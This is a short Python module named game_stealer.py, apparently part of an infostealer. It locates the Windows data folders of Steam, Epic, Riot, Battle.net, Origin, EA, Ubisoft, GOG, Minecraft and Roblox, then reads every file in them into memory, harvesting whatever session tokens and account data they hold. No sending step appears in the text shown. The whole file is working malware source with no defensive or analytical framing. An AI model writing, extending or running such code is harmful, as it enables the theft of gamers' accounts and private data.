# game_stealer.py
import os
from config import APPDATA, LOCAL

GAME_PATHS = {
    "steam": [os.path.join(LOCAL, "Steam"), os.path.join(APPDATA, "Steam"),
              r"C:\Program Files (x86)\Steam", r"C:\Program Files\Steam"],
    "epic": [os.path.join(LOCAL, "EpicGamesLauncher"), os.path.join(APPDATA, "Epic")],
    "riot": [os.path.join(LOCAL, "Riot Games"), os.path.join(APPDATA, "Riot Games")],
    "battlenet": [os.path.join(APPDATA, "Battle.net"), os.path.join(LOCAL, "Battle.net")],
    "origin": [os.path.join(LOCAL, "Origin"), os.path.join(APPDATA, "Origin")],
    "ea": [os.path.join(LOCAL, "Electronic Arts"), os.path.join(APPDATA, "Electronic Arts")],
    "ubisoft": [os.path.join(LOCAL, "Ubisoft Game Launcher"), os.path.join(APPDATA, "Ubisoft")],
    "gog": [os.path.join(LOCAL, "GOG.com"), os.path.join(APPDATA, "GOG.com")],
    "minecraft": [os.path.join(APPDATA, ".minecraft")],
    "roblox": [os.path.join(LOCAL, "Roblox")],
}

def collect_games():
    out = {}
    for name, paths in GAME_PATHS.items():
        for p in paths:
            if not os.path.isdir(p):
                continue
            files = {}
            for root, _, fns in os.walk(p):
                for fn in fns:
                    fp = os.path.join(root, fn)
                    rel = os.path.relpath(fp, p)
                    try:
                        files[rel] = open(fp, "rb").read()
                    except Exception:
                        pass
            out[name] = files
            break
    return out
